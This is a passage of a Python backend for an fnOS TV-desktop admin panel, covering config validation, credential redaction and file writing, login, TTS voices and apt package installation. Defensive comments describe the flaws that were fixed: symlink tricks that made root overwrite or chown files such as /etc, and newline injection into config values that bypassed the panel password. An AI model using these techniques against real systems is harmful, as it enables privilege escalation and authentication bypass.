                          mode=0o600, uid=uid, gid=gid, log=log)
    return data, user, path


def media_tv_login(server, username, password):
    """按影视TV 自己的登录方式换 token：v2 loginByPassword + sha256(口令)。"""
    import urllib.request
    base = str(server or "").strip().rstrip("/")
    if base.endswith("/v"):
        base = base[:-2].rstrip("/")
    if not base:
        raise RuntimeError("先填服务器地址，例如 http://127.0.0.1:5666")
    if "://" not in base:
        base = "http://" + base
    sha = hashlib.sha256(str(password or "").encode("utf-8")).hexdigest()
    payload = json.dumps({"username": username, "password": sha,
                          "app_name": "trimemedia-web"}).encode("utf-8")
    req = urllib.request.Request(base + "/v/api/v2/user/loginByPassword", data=payload,
                                 headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(req, timeout=15) as resp:
        obj = json.loads(resp.read().decode("utf-8", "replace") or "{}")
    if int(obj.get("code") or 0) != 0:
        raise RuntimeError("登录失败：%s" % (obj.get("msg") or ("code=%s" % obj.get("code"))))
    token = str(((obj.get("data") or {}).get("token") or "")).strip()
    if not token:
        raise RuntimeError("登录成功但没拿到 token（服务端接口版本不一致）")
    return token, base


def media_tv_public():
    data, user, path = read_media_tv_config()
    return {"ok": True,
            "server": data.get("server") or "",
            "username": data.get("username") or "",
            "has_password": bool(data.get("password")),
            "has_token": bool(data.get("token")),
            "decode_mode": data.get("decode_mode") or "auto",
            "quality": data.get("quality") or "auto",
            "aspect": data.get("aspect") or "default",
            "audio_channels": data.get("audio_channels") or "auto",
            "image_mode": data.get("image_mode") or "auto",
            "auto_next": bool(data.get("auto_next", 1)),
            "show_play_info": bool(data.get("show_play_info", 0)),
            "audio_spdif": bool(data.get("audio_spdif", 0)),
            "subtitle_language": data.get("subtitle_language") or "",
            "audio_language": data.get("audio_language") or "",
            "user": user,
            "path": path or ""}


def media_tv_state():
    """面板侧读影视TV 配置（脱敏后的公开字段）。非 root 经 helper。"""
    if not am_root():
        got = helper_json("mediatv-state", timeout=60, default=None)
        if isinstance(got, dict):
            return got
        return {"ok": False, "error": "读取影视TV配置失败（特权 helper 未就绪）"}
    return media_tv_public()


def media_tv_login_via_helper(server, username, password):
    """登录换 token：要读旧口令、要写用户家目录，整段交给 root 侧。"""
    payload = json.dumps({"server": server, "username": username,
                          "password": password}, ensure_ascii=False)
    if not spool_write("mediatv.login", payload):
        raise RuntimeError("登录请求投递失败（/run/fntv 不可用）")
    rc, out = helper("mediatv-login", timeout=90)
    text = (out or "").strip()
    try:
        got = json.loads(text)
    except ValueError:
        got = None
    if not isinstance(got, dict):
        raise RuntimeError("登录失败：%s" % (text[-160:] or "helper 未返回结果"))
    if rc != 0 and not got.get("ok"):
        raise RuntimeError(got.get("error") or "登录失败")
    return got


def read_conf():
    conf = dict(DEFAULTS)
    try:
        with open(CONF_PATH, encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, v = line.split("=", 1)
                conf[k.strip()] = v.strip()
    except OSError:
        pass
    return conf


# ---------------------------------------------------------------- 脱敏
# 审计 v2 F-12（2026-12-09）：只给 /api/config 清了 panel_pwd/nas_pass，
# /api/status 直接把 `dict({k: conf[k] for k in DEFAULTS})` 序列化出去，
# NAS 账号密码原样回显。默认空密码时就等于"内网谁都能读到 NAS 口令"。
# 现在两条响应共用这一处脱敏，新增敏感键只要加进 SECRET_CONF_KEYS。
SECRET_CONF_KEYS = ("panel_pwd", "nas_pass")


def redact_conf(conf):
    """把敏感字段换成空串，另给一个 <key>_set 布尔表示「存没存」。"""
    out = dict(conf)
    for key in SECRET_CONF_KEYS:
        out["%s_set" % key] = bool(str(conf.get(key) or ""))
        out[key] = ""
    return out


def album_cred_file(conf=None):
    """相册凭据文件路径：跟随配置里的桌面用户，而不是写死 tvuser。

    写死会导致：向导里填别的用户时，root 在 /home/tvuser 下凭空建目录、
    写成 0600 的 root 文件，真实登录用户读不到，电视端仍然要求登录。
    """
    user = str((conf or {}).get("user") or "").strip() or detect_user()
    home = user_home(user)
    if not home:
        home = "/home/%s" % user if user else "/root"
    return os.path.join(home, ".cache", "fnos-tv-album", "credentials.json")


def apply_album_creds(conf):
    """把面板里填的 NAS 账号密码写成相册后端的凭据文件（非 root 经 helper）。"""
    if not am_root():
        rc, _out = helper("user-files", timeout=30)
        return rc == 0
    return _apply_album_creds_root(conf)


def _apply_album_creds_root(conf):
    """把面板里填的 NAS 账号密码写成相册后端的凭据文件。

    相册（8766）和 TV 启动器的「免登录预热」都读这个文件，所以用户只要在
    飞牛TV桌面面板里填一次，电视上就再也不用输密码。

    审计 2026-12-09（F-03）：旧实现用固定的 credentials.json.part 写，
    再 chown 凭据目录 —— 两处都跟随符号链接。桌面用户预先把 .part 做成
    指向任意 root 文件的链接，root 就会把那个文件截断写成 JSON、并把属主
    改成他；把 ~/.cache/fnos-tv-album 做成指向 /etc 的链接，root 就把 /etc
    chown 给他。现在走 safe_paths：父目录逐级 O_NOFOLLOW，文件随机名 +
    O_EXCL，属主用 fchown 作用在 fd 上。
    """
    user = str(conf.get("nas_user") or "").strip()
    password = conf.get("nas_pass") or ""      # 别叫 pwd：会遮蔽 pwd 模块
    cred_file = album_cred_file(conf)
    try:
        if not user or not password:
            return True
        owner = str(conf.get("user") or "").strip() or detect_user()
        pw = pwd.getpwnam(owner)
        body = json.dumps({"username": user, "password": password},
                          ensure_ascii=False) + "\n"
        safe_paths.write_file(cred_file, body, mode=0o600,
                              uid=pw.pw_uid, gid=pw.pw_gid, dir_mode=0o700,
                              log=log)
        log("相册自动登录账号已更新：%s" % user)
        return True
    except safe_paths.UnsafePath as exc:
        # 相册目录被换成链接：拒绝写入并留痕。宁可让电视端要求登录，
        # 也不能让 root 顺着链接去写别处的文件。
        log("相册凭据目录不安全，已拒绝写入：%s" % exc)
        return False
    except (OSError, KeyError) as exc:
        log("写相册凭据失败：%r" % (exc,))
        return False


def write_conf(values):
    conf = dict(DEFAULTS)
    conf.update({k: v for k, v in values.items() if k in DEFAULTS})
    os.makedirs(PKGETC, exist_ok=True)
    # BUG-4 修复（源头闸）：write_conf 是所有改密路径（HTTP / CLI apply /
    # setup）的唯一落盘点。密码一变就清空全部会话 token——TOKENS 以密码值
    # 为键，只删旧键的话，改回原密码会让改密前泄露的 token 在 TTL 内复活。
    on_disk = read_conf()
    old_pwd = on_disk.get("panel_pwd", "")
    # BUG-5 修复（源头闸）：陈旧快照不许把用户自己的口令打回默认口令。
    # 首装时 install_now() 拿「安装开始那一刻」的 conf 快照，跑完几分钟的安装
    # 流程再整份写回；而用户在这几分钟里正被强制改密（新装默认口令必须先改）。
    # 结果就是：改完密码 → 桌面拉起来 → 密码又变回 123456789，还被要求重设。
    # 只要盘上已经是用户自己的口令（非空且不是默认值），任何写回默认口令的
    # 请求一律不认，沿用盘上的口令与 must_change。空盘/首装（空或默认 → 默认）
    # 不受影响；设置页「留空＝保持原密码」也由这条兜住。
    disk_pwd = str(on_disk.get("panel_pwd") or "")
    if disk_pwd and disk_pwd != DEFAULT_PANEL_PWD and \
            str(conf.get("panel_pwd") or "") == DEFAULT_PANEL_PWD:
        log("拒绝把面板密码写回默认口令：沿用已有口令（疑似陈旧配置快照）")
        conf["panel_pwd"] = disk_pwd
        conf["panel_must_change"] = str(on_disk.get("panel_must_change") or "0")
    body = "# fnos-desktop 配置（由应用中心写入，勿手工改格式）\n"
    body += "version=%s\n" % _detect_version()
    # 持久化全部配置项（含 stop_deps / disabled_units）。曾用固定 key 列表
    # 导致「依赖服务」开关与被停用的服务列表保存后丢失，开关状态还原、
    # 下次启动桌面时也无法恢复先前停用的服务。
    for key in DEFAULTS:
        val = str(conf[key])
        # 双保险（BUG-1）：validate 已拒绝换行，这里再挡一道，防未来新增
        # 字段/新调用路径绕过校验把换行写进逐行格式的配置里。
        if "\n" in val or "\r" in val:
            raise ValueError("配置项 %s 含换行符，禁止写盘（会注入新配置行）" % key)
        body += "%s=%s\n" % (key, val)
    atomic_write(CONF_PATH, body, mode=0o600)
    if str(conf.get("panel_pwd", "")) != old_pwd:
        TOKENS.clear()


def ensure_default_panel_cred():
    """把「装上就有密码」这条语义落到磁盘（老配置补齐 / 首装写默认口令）。

    只在缺字段时动：已经自己设过密码的人，升级不会被重置成默认口令。
    2026-12-11 起面板不再支持「留空 = 免密」——空值就是默认口令 + 强制改密。

    判「缺不缺」看的是配置文件里有没有这一行，而不是 read_conf 出来的值：
    read_conf 从 DEFAULTS 起步，panel_user 默认就是 admin，只看值永远判成
    「已经有了」，那一行就永远写不进文件（真机踩过：补完还是没落盘）。
    """
    try:
        conf = read_conf()
        keys = set()
        try:
            with open(CONF_PATH, encoding="utf-8") as fh:
                for line in fh:
                    line = line.strip()
                    if not line or line.startswith("#") or "=" not in line:
                        continue
                    keys.add(line.split("=", 1)[0].strip())
        except OSError:
            pass
        cur_pwd = str(conf.get("panel_pwd") or "")
        changed = False
        if "panel_user" not in keys or not str(conf.get("panel_user") or "").strip():
            conf["panel_user"] = DEFAULT_PANEL_USER
            changed = True
        if not cur_pwd:
            conf["panel_pwd"] = DEFAULT_PANEL_PWD
            conf["panel_must_change"] = "1"
            changed = True
        elif cur_pwd == DEFAULT_PANEL_PWD and \
                norm_bool(conf.get("panel_must_change"), "0") != "1":
            conf["panel_must_change"] = "1"
            changed = True
        if changed:
            write_conf(conf)
            log("面板凭据已补齐：账号 %s%s" % (
                conf["panel_user"],
                "，首次登录必须修改密码" if conf["panel_pwd"] == DEFAULT_PANEL_PWD else ""))
    except Exception as exc:                      # noqa: BLE001
        log("补齐面板默认凭据失败：%r" % (exc,))


# ---------------------------------------------------------------- 回答语音
# 面板只负责「选哪个音色」，合成与播放都在电视那头（启动器进程里有音频会话）。
# 音色是微软 edge-tts 的 ShortName，真机用 list_voices 核对过都在线。
TTS_VOICES = (
    ("zh-CN-XiaoxiaoNeural", "晓晓 · 女 · 标准播音（默认）"),
    ("zh-CN-YunyangNeural", "云扬 · 男 · 新闻播报"),
    ("zh-CN-YunjianNeural", "云健 · 男 · 解说腔"),
    ("zh-CN-YunxiNeural", "云希 · 男 · 年轻"),
    ("zh-CN-YunxiaNeural", "云夏 · 男 · 少年"),
    ("zh-CN-XiaoyiNeural", "晓伊 · 女 · 柔和"),
    ("zh-CN-liaoning-XiaobeiNeural", "晓北 · 女 · 东北腔"),
    ("zh-CN-shaanxi-XiaoniNeural", "晓妮 · 女 · 陕西腔"),
    ("zh-TW-HsiaoChenNeural", "晓臻 · 女 · 台湾腔"),
)
TTS_VOICE_DEFAULT = "zh-CN-XiaoxiaoNeural"


def tts_voice_current():
    voice = str(read_conf().get("tts_voice") or "").strip()
    return voice or TTS_VOICE_DEFAULT


def tts_voices_payload(current):
    """目录 + 当前值（当前值是手填的自定义音色时也列出来，别让它消失）。"""
    items = [{"id": vid, "label": label} for vid, label in TTS_VOICES]
    if current and current not in [i["id"] for i in items]:
        items.insert(0, {"id": current, "label": current + "（自定义）"})
    return items


def tts_status_payload():
    current = tts_voice_current()
    if tts_engine is None:
        return {"ok": False, "available": False,
                "error": "语音模块未加载：%s" % TTS_IMPORT_ERROR,
                "voice": current, "voices": tts_voices_payload(current)}
    st = dict(tts_engine.status())
    st.update({"ok": True, "available": True, "voice": current,
               "voices": tts_voices_payload(current),
               "cloned": bool(st.get("cloned"))})
    return st


def ctl_cmd(payload, timeout=3):
    """给电视控制口发一条命令（面板是 root，能连桌面用户那条 socket）。"""
    user = str(read_conf().get("user") or "").strip() or detect_user()
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        uid = os.getuid()
    path = "/tmp/fnos-tv-ctl-%d" % uid
    try:
        sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.connect(path)
        sock.sendall(json.dumps(payload, ensure_ascii=False).encode("utf-8"))
        reply = sock.recv(8192).decode("utf-8", "ignore")
        sock.close()
    except OSError as exc:
        return None, "连不上电视那头（%s）：桌面没在跑？" % (exc,)
    try:
        data = json.loads(reply) if reply else {}
    except ValueError:
        data = {}
    if not data.get("ok"):
        return None, str(data.get("error") or "电视没有回应")
    return data, ""


def ctl_speak(text):
    """让电视念一句试听：控制口归桌面用户所有，面板是 root 才连得上。"""
    return ctl_cmd({"t": "speak", "text": text})


def validate(values):
    """校验并归一化配置，返回 (conf, error)。"""
    conf = dict(DEFAULTS)
    conf.update({k: v for k, v in values.items() if k in DEFAULTS and v is not None})

    nas_user = str(conf.get("nas_user") or "").strip()
    nas_pass = str(conf.get("nas_pass") or "")
    if bool(nas_user) != bool(nas_pass):
        return None, "NAS 账号和密码要一起填（或都留空）：电视桌面所有应用都靠它登录"
    if nas_user and len(nas_user) > 64:
        return None, "NAS 账号过长"
    if len(nas_pass) > 256:
        return None, "NAS 密码过长（最多 256 字符）"
    # BUG-1 修复：desktop.conf 是逐行 key=value，值里带换行等于注入新的配置行
    # （read_conf 后行覆盖前行）。panel_pwd 早有此检查，nas_user/nas_pass 漏了：
    # 含 \n 的 NAS 密码能把 panel_pwd= 写在后面清空面板密码（鉴权绕过），还能
    # 污染 user 字段（卸载执行器会把它插进 root heredoc）。一律拒绝。
    if re.search(r"[\r\n]", nas_user) or re.search(r"[\r\n]", nas_pass):
        return None, "NAS 账号 / 密码不能包含换行符"
    conf["nas_user"] = nas_user
    conf["nas_pass"] = nas_pass

    # 只做 TV 桌面：老配置里的 xfce / gnome / none 一律归一到 tv，
    # 不再因为历史值把安装卡在「不支持的桌面环境」。
    conf["de"] = "tv"

    user = str(conf["user"]).strip()
    if user:
        if not USERNAME_RE.match(user):
            return None, "用户名不合法：只允许小写字母、数字、下划线，1～32 位"
        try:
            pw = pwd.getpwnam(user)
        except KeyError:
            return None, "系统中不存在用户：%s" % user
        if pw.pw_uid < 1000:
            return None, "不能使用系统账号作为桌面登录用户：%s" % user
    else:
        conf["user"] = detect_user() or ""

    for key in ("root_login", "audio", "autostart", "stop_deps"):
        conf[key] = norm_bool(conf[key], DEFAULTS[key])
    # 面板账号：默认 admin。只当登录标识，不做权限分级，所以允许字母数字和
    # 少量符号，长度受限，且不能含控制字符（会破坏逐行配置格式）。
    user_val = str(conf.get("panel_user") or "").strip() or DEFAULT_PANEL_USER
    if not re.match(r"^[A-Za-z0-9_.@-]{1,32}$", user_val):
        return None, "面板账号不合法：只允许字母、数字和 _ . @ -，1～32 位"
    conf["panel_user"] = user_val

    pwd_val = str(conf.get("panel_pwd") or "")
    if len(pwd_val) > 64:
        return None, "面板访问密码过长（最多 64 字符）"
    if re.search(r"[\r\n]", pwd_val):
        return None, "面板访问密码不能包含换行"
    # 2026-12-11：不再允许「留空 = 免密」。空值（含老配置、CLI 传空串）
    # 一律回落成默认口令，并把 must_change 打开——面板默认就是有密码的，
    # 想空着进门只能先拿默认口令登录再改。
    if not pwd_val:
        pwd_val = DEFAULT_PANEL_PWD
        conf["panel_must_change"] = "1"
    conf["panel_pwd"] = pwd_val
    conf["panel_must_change"] = norm_bool(
        conf.get("panel_must_change"), "0")
    # 兜底：口令只要还是默认值，就必须改密，不允许把默认口令当成品长期用。
    if pwd_val == DEFAULT_PANEL_PWD:
        conf["panel_must_change"] = "1"
    return conf, None


def detect_user():
    """挑一个第一个普通用户作为桌面登录账号。"""
    for entry in sorted(pwd.getpwall(), key=lambda e: e.pw_uid):
        if 1000 <= entry.pw_uid < 65534 and entry.pw_name not in (
                "nobody", "systemd-network", "dbus"):
            return entry.pw_name
    return ""


def user_home(user):
    try:
        return pwd.getpwnam(user).pw_dir
    except KeyError:
        return ""


# ---------------------------------------------------------------- 安装状态

def set_state(state, step="", progress=0, error=""):
    atomic_write(STATE_PATH, json.dumps({
        "state": state, "step": step, "progress": int(progress),
        "error": error, "ts": int(time.time()),
    }, ensure_ascii=False))


def get_state():
    try:
        with open(STATE_PATH, encoding="utf-8") as fh:
            st = json.load(fh)
    except (OSError, ValueError):
        return {"state": "idle", "step": "", "progress": 0, "error": "", "ts": 0}
    if st.get("state") == "running":
        pid_file = LOCK_PATH
        alive = False
        try:
            with open(pid_file, encoding="utf-8") as fh:
                pid = int(fh.read().strip())
        except PermissionError:
            # 面板用户读不到 root 写的锁：不能据此判死（保守当活着，
            # 由安装自己写 done/failed 收尾）。
            pid = 0
            alive = True
        except (OSError, ValueError):
            pid = 0
        if pid:
            try:
                os.kill(pid, 0)
                alive = True
            except ProcessLookupError:
                alive = False
            except PermissionError:
                # 2.7.91：安装进程是 root（fntv-privd 里跑），面板用户
                # os.kill 必然 EPERM。以前这里一并当「已退出」，于是全新
                # 安装时进度条永远停 0%、「安装进程已退出」（真机复现）。
                alive = True
            except OSError:
                alive = False
        if not alive and not pid and time.time() - float(st.get("ts") or 0) < 180:
            # 刚排队、锁还没写上的窗口，别急着判失败
            alive = True
        if not alive:
            return {"state": "failed", "step": "安装进程已退出",
                    "progress": 0, "error": "请查看安装日志", "ts": int(time.time())}
    return st


def tail_apt_issue():
    """读出上一次 apt 失败的原因分析（没有则返回空列表）。"""
    try:
        with open(APT_ISSUE_PATH, encoding="utf-8") as fh:
            return [ln.strip() for ln in fh if ln.strip()]
    except OSError:
        return []


def _tail_file(path, lines=40, root_only=False):
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            data = fh.readlines()
    except OSError:
        return []
    if root_only:
        return [ln.rstrip("\n") for ln in data[-lines:] if ln.strip()]
    return ["".join(data[max(0, len(data) - lines):]).rstrip("\n")]


LOGIN_NOISE = ("dbus-update-activation-environment", "gpg-agent",
               "dbus-update-activation-environment: warning")
# 与登录失败无关的应用日志（NAS 上常驻跑的浏览器等会写进同一个文件）
LOGIN_IRRELEVANT = ("chrome/", "ERROR:chrome", "socket_manager.cc",
                    "new_tab_ui.cc", "thunar-volman:", "isPrimaryInstance")


def login_diagnostics(user):
    """采集图形登录失败的诊断信息。

    登录失败时用户往往只看到一句「未能载入安全会话」，无从查起。
    这里把真正有用的日志抓出来：xfce4-session 自己的报错、lightdm 的会话
    事件、以及本应用已知的运行依赖是否齐备，让面板能直接给出原因。
    """
    out = []
    home = user_home(user)
    xse = os.path.join(home, ".xsession-errors") if home else ""
    if xse and os.path.exists(xse):
        # 只取有诊断价值的行，过滤掉无害噪音
        raw = "\n".join(_tail_file(xse, 400, root_only=True))
        keep = [ln for ln in raw.splitlines()
                if ln.strip()
                and not any(n in ln for n in LOGIN_NOISE)
                and not any(n in ln for n in LOGIN_IRRELEVANT)]
        if keep:
            out.append("── ~/.xsession-errors（登录会话报错）──")
            out.extend(keep[-25:])
    # lightdm 会话事件
    ldm = "\n".join(_tail_file("/var/log/lightdm/lightdm.log", 400, root_only=True))
    keep = [ln for ln in ldm.splitlines()
            if any(k in ln for k in ("authentication", "Running command",
                                     "Session stopped", "Failed", "Xauthority"))]
    if keep:
        out.append("── lightdm 会话事件 ──")
        out.extend(keep[-12:])
    # 运行依赖自检
    out.append("── 会话运行依赖自检 ──")
    missing = session_runtime_ok()
    out.append("dbus-launch: %s" % ("缺失 ✗" if any("dbus-launch" in m for m in missing)
                                   else "正常 ✓"))
    out.append("xfconfd: %s" % ("缺失 ✗" if any("xfconfd" in m for m in missing)
                                else "正常 ✓"))
    out.append("pam_systemd: %s" % ("缺失 ✗" if any("pam_systemd" in m for m in missing)
                                   else "正常 ✓"))
    session_file = DE_SESSION_FILE.get(read_conf().get("de", ""), "")
    out.append("会话入口: %s" % ("缺失 ✗" if session_file and not os.path.exists(session_file)
                                else "正常 ✓"))
    # 磁盘实体验证：dpkg 说已装不等于文件在
    de_now = read_conf().get("de", "")
    miss_files = de_runtime_missing(de_now)
    out.append("关键文件（磁盘实测）: %s"
               % ("全部就绪 ✓" if not miss_files else "缺失 ✗ " + " ".join(miss_files)))
    if not user_home_writable(user):
        out.append("家目录权限: 异常 ✗（会导致登录后立即退出）")
    if out and "登录会话报错" not in "".join(out):
        out.insert(0, "未发现 ~/.xsession-errors 中的致命报错。")
    return out


def tail_log(lines=40):
    try:
        with open(LOG_PATH, encoding="utf-8", errors="replace") as fh:
            return "".join(fh.readlines()[-lines:])
    except OSError:
        return ""


# ---------------------------------------------------------------- 安装流程

def apt_update():
    log("apt-get update ...")
    rc, out = run(["apt-get", "update", "-o", "Acquire::Retries=3"], timeout=900)
    if rc != 0:
        log("apt-get update 失败(rc=%s)" % rc)
        log(out[-1500:])
    return rc


def _explain_apt_failure(out):
    """把 apt 的依赖报错翻译成用户能看懂的原因。

    fnOS 会把 avahi / pipewire 等基础包换成自己的 +trim 版本，与 Debian 官方源
    的版本要求对不上。此时 MATE / GNOME 这类依赖 gvfs 或 pipewire 的桌面会
    装不上，而 apt 只会说「无法修正错误」，用户完全看不出是系统包冲突。
    """
    hints = []
    if re.search(r"libavahi-(common3|client3)", out) and "无法定位| unmet|依赖" in out:
        hints.append(
            "系统自带的 avahi 是 fnOS 定制版本（带 +trim），与 Debian 官方源要求的"
            "版本不一致，导致依赖它的桌面（如 MATE / GNOME 的 gvfs）无法安装。"
            "这是 fnOS 系统包与官方源的冲突，不是本应用的问题。")
    if re.search(r"libpipewire-0\.3-0|libspa-0\.2", out) and "无法定位| unmet|依赖" in out:
        hints.append(
            "系统 pipewire 库版本与 Debian 官方源要求的不一致（fnOS 装了 backports "
            "新版）。面板会在装 GNOME 前自动把 pipewire 栈钉到 backports；"
            "若仍失败，可执行 apt-get update 后重试。")
    if re.search(r"trying to overwrite .?/usr/bin/ffmpeg", out):
        hints.append(
            "fnOS 的 trim 包自带了 /usr/bin/ffmpeg（指向 /usr/trim/lib/mediasrv/ffmpeg），"
            "与 Debian 官方源的 ffmpeg 包冲突。apt 一旦顺手升级 ffmpeg 就会整条事务中止，"
            "被连累的包（pulseaudio 等）会停在「已解包未配置」。面板已改用 "
            "apt-get install --no-upgrade，并在安装前先 dpkg --configure 收尾半成品包；"
            "若仍看到本提示，说明是别的流程在升级 ffmpeg。")
    if not hints and re.search(r"E: 无法定位软件包", out):
        bad = re.findall(r"E: 无法定位软件包 (\S+)", out)
        if bad:
            hints.append("以下软件包在当前软件源中不存在：%s。请确认系统 apt 源可用。"
                         % " ".join(bad[:5]))
    return hints


def apt_install(packages):
    packages = [p for p in packages if p]
    if not packages:
        return True
    missing = [p for p in packages if not pkg_installed(p)]
    if not missing:
        log("软件包已全部安装，跳过：%s" % " ".join(packages))
        return True
    log("安装软件包：%s" % " ".join(missing))
    # 先收尾「解包了但没配置完」的包（iU / iF / iH / it）。apt-get install 不认
    # 这个状态，会把它当成没装、重新解包一遍；真机（laomi 2026-12-06）上这条路
    # 还把无关的 ffmpeg 升级拖进同一事务，ffmpeg 想覆盖 fnOS trim 包自带的
    # /usr/bin/ffmpeg，dpkg 当场拒绝，整条事务中止 —— pulseaudio 就永远停在 iU：
    # /etc/pulse/default.pa 没生成，服务起不来，表现出来就是「装好了却没有声音」。
    # 这种包真正缺的只是 configure，所以先 dpkg --configure，绕开 apt 的依赖解析。
    half = [p for p in missing if pkg_unconfigured(p)]
    if half:
        log("以下包已解包但未配置完成，先 dpkg --configure：%s" % " ".join(half))
        rc, out = run(["dpkg", "--configure", "--force-confdef",
                       "--force-confold"] + half, timeout=900)
        _rotate_if_big(LOG_PATH)
        with open(LOG_PATH, "a", encoding="utf-8") as fh:
            fh.write(out)
        for p in packages:
            _PKG_INTACT_CACHE.pop(p, None)
        if rc != 0:
            log("dpkg --configure 未能全部完成（rc=%s），继续尝试 apt 安装" % rc)
        missing = [p for p in missing if not pkg_installed(p)]
        if not missing:
            log("dpkg --configure 后软件包已就绪：%s" % " ".join(half))
            return True
        log("仍需安装：%s" % " ".join(missing))
    # dpkg 记为已装但文件缺失（安装中断/被删）的包，apt install 不会补文件，
    # 必须 --reinstall 才能真正把文件写回去。
    broken = [p for p in missing if dpkg_state_installed(p)]
    # --no-upgrade：意图是「只装缺的包，不顺手升级别的包」。注意它**挡不住**
    # fnOS 上的 ffmpeg 升级（apt 把它算成修复 libav* 版本不一致的必需项），
    # 真正管用的是下面这步 hold_conflicts：把入口文件已被 trim 包占着的包钉住，
    # 否则 dpkg 会以「trying to overwrite /usr/bin/ffmpeg」中止整条事务。
    release_stale_holds()
    hold_conflicts(list(missing) + list(packages) + ["ffmpeg"])
    args = ["apt-get", "install", "-y", "--no-upgrade",
            "-o", "Dpkg::Options::=--force-confold",
            "-o", "Dpkg::Options::=--force-confdef"]
    if broken:
        log("以下包 dpkg 记为已装但文件不完整，使用 --reinstall 修复：%s"
            % " ".join(broken))
        args.append("--reinstall")
        args.extend(broken)
    rc, out = run(args + missing, timeout=3600)
    # 安装可能刚把文件补回来，缓存必须失效，否则后续校验会拿旧结果。
    for p in packages:
        _PKG_INTACT_CACHE.pop(p, None)
    _rotate_if_big(LOG_PATH)
    with open(LOG_PATH, "a", encoding="utf-8") as fh:
        fh.write(out)
    if rc != 0 and "trying to overwrite" in out:
        # 兜底自愈：真机上偶尔会遇到没被 find_file_conflicts 覆盖到的路径冲突
        # （不止 /usr/bin/<包名>）。把候选包全量扫一遍、钉住后再重试一次，
        # 命中一次就够，重试失败仍按原有逻辑报错，不无限重试。
        newly = hold_conflicts()
        for pkg in missing:
            owner = _path_owner("/usr/bin/%s" % pkg)
            if owner and owner != pkg and pkg not in newly:
                newly |= set(hold_conflicts([pkg]))
        if newly:
            log("检测到文件覆盖冲突，已钉住 %s，重试一次安装"
                % " ".join(sorted(newly)))
            rc, out = run(args + missing, timeout=3600)
            for p in packages:
                _PKG_INTACT_CACHE.pop(p, None)
            _rotate_if_big(LOG_PATH)
            with open(LOG_PATH, "a", encoding="utf-8") as fh:
                fh.write(out)
    if rc != 0:
        still = [p for p in missing if not pkg_installed(p)]
        if still:
            log("安装失败，仍缺少：%s" % " ".join(still))
            for hint in _explain_apt_failure(out):
                log("[原因分析] " + hint)
            with open(APT_ISSUE_PATH, "w", encoding="utf-8") as fh:
                fh.write("\n".join(_explain_apt_failure(out)) + "\n")
            return False
        log("apt 返回非零但软件包实际已就绪，继续。")
    return True


def dpkg_state_installed(pkg):
    """只看 dpkg 状态位，不校验文件（用于区分「没装」与「装了但文件缺失」）。"""
    rc, out = run(["dpkg-query", "-W", "-f=${db:Status-Status}", pkg], timeout=30)
    return rc == 0 and out.strip() == "installed"


def pkg_files_intact(pkg):
    """dpkg 记为已装、但文件实际缺失（安装中断/被删）时返回 False。

    审计 2026-11-24：面板每 2 秒轮询一次状态，原来每轮都对每个包跑
    dpkg -L 再逐文件 lexists，桌面包装多了以后是持续的 CPU/IO 开销。
    这里加 15 秒缓存；安装流程在重装后会显式清缓存（见 ensure_packages）。
    """
    now = time.time()
    hit = _PKG_INTACT_CACHE.get(pkg)
    if hit and now - hit[1] < 15:
        return hit[0]
    rc, out = run(["dpkg", "-L", pkg], timeout=60)
    if rc != 0:
        return True  # dpkg 已不认识该包，交给 pkg_installed 判断
    paths = [ln.strip() for ln in out.splitlines() if ln.strip().startswith("/")]
    result = True if not paths else all(os.path.lexists(p) for p in paths)
    _PKG_INTACT_CACHE[pkg] = (result, now)
    return result


def dpkg_status_abbrev(pkg):
    """dpkg 的三字母状态缩写：ii=已配置完，iU=已解包未配置，iF=半配置，it=待触发器。"""
    rc, out = run(["dpkg-query", "-W", "-f=${db:Status-Abbrev}", pkg], timeout=30)
    return out.strip() if rc == 0 else ""


def pkg_unconfigured(pkg):
    """已解包但没配置完的包（iU / iF / iH / it）。

    这种包文件已经在磁盘上，dpkg 却记为未就绪。apt 不会替它补 configure，而是
    按「没装」重新解包一遍，顺带把整条依赖链升级一次；真机上就是这样把 ffmpeg
    升级拖进来、撞上 trim 包自带的 /usr/bin/ffmpeg 后整条事务中止，pulseaudio
    永远停在 iU。判定它、交给 dpkg --configure，是唯一不碰 apt 的解法。
    """
    st = dpkg_status_abbrev(pkg)
    # dpkg 输出是 3 个字符（如 "iU "），strip 之后只剩 2 个；状态位是第二个字符。
    # 必须按下标取，写成成员判断 st[1:2] in "UFHWt" 时空串也成立，会误判。
    return len(st) >= 2 and st[1] in "UFHWt"


def pkg_installed(pkg):
    if not dpkg_state_installed(pkg):
        return False
    # 只信 dpkg 状态位会把「记为已装但文件被删」的破损状态当成就绪，
    # 表现为面板报「桌面已就绪」而用户登录报 xfce4-session 错误。
    return pkg_files_intact(pkg)


# 1.11 及更早版本会为「输入法 / 系统浏览器 / 远程桌面」这些可选项装一堆包。
# 精简版只留 TV 桌面，但这些包在**升级安装**时不会被 apt 自动带走 —— 新版本不再
# 引用它们并不等于卸载，会一直躺在系统里（真机升级到 2.0.0 后实测残留：
# fcitx5-frontend-gtk2、libfcitx5gclient2、x11vnc、novnc、websockify）。
# 这里做一次性清理，只动写死的白名单。
LEGACY_OPTIONAL_PKGS = (
    "firefox-esr",
    "x11vnc",
    "novnc",
    "websockify",
    "python3-websockify",
    "fcitx5",
    "fcitx5-chinese-addons",
    "fcitx5-config-qt",
    "fcitx5-module-wayland",
    "fcitx5-frontend-gtk2",
    "fcitx5-frontend-gtk3",
    "fcitx5-frontend-qt5",
    "libfcitx5gclient2",
)


def _pkg_foreign_dependents(pkg):
    """依赖 pkg、但不在清理白名单里的已安装包。

    purge 一个包会连带卸载它的反向依赖，所以动手前必须确认：除了我们自己
    要清的那几个，没有别人还靠它活着。
    """
    rc, out = run(["apt-cache", "rdepends", "--installed", pkg], timeout=60)
    if rc != 0:
        return []
    names = []
    for line in out.splitlines():
        name = line.strip().lstrip("|").strip()
        # 输出是「<包名> / Reverse Depends: / 缩进的依赖」，表头不是包名。
        # 按整行判断，不能靠跳过第一行——表头在第二行，漏掉它就会把
        # "Reverse Depends" 当成一个依赖，于是所有包都被判成「有人依赖」。
        if not name or name == pkg or name.startswith("Reverse Depends"):
            continue
        name = name.split(":")[0].split()[0].strip()
        if not name or name in LEGACY_OPTIONAL_PKGS:
